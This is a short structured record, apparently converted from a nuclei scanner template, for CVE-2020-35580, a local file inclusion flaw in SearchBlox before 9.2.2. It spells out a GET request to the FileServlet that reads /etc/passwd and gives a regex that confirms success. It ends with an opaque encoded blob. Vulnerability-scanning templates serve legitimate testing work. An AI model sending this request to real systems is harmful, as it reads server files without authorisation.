# Slot: 6c5338daf9baedf8
## Domain
security/nuclei/high

## Invariant
SearchBlox <9.2.2 - Local File Inclusion

## Context
tags: cve2020, cve, lfi, searchblox, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2020/CVE-2020-35580.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/searchblox/servlet/FileServlet?col=9&url=/etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or

## Embedding
7e/7/xPy+gT68w/3DfQD9gAFAvULBw33+gIG9QDF/P0J+xIA/AX8CgIE/A7y+gr7Cv4I6u4JCfoOEOsJDBHQEBML9u35/fgCBh4IA/jy9+f7/gb9+gADEQz9B/EQ/uYFFQL+f+wF8vURDfrxB/4R/wro//j6+/gH//Ya8woHChP+D/sM8/sHB/X+B/X7/wH/9wzfDAHo9g7jEgACGgfxFPv6ACHv6vASBwP5+wjw+/nzJPMH9/P7Bv72+wEDEur1Bf0W9wHzDPMpBvwF6AMA4gnx+v8WBuf69g0QAv767q375wP2+vwH9RULA+7wA/Yn8AENC+zu+hH+KQEK8gkIA+kJBfUWBQz7+fvkFvgGBwX7DRMCChLv9vH/+w739vgTCBb7GvQDE/wB+hcFBAD4C/AF8/oSBPYaA/r29/MLAK34HwruChHi7Az2CwP96hARDBX47v07+vQA+gMD/QYOGfkI/wQHA/n6DOQDAe4D9QX5/AH/DBEKDfMDCRv5Egv5

## Metadata
- source: marked
- severity: high
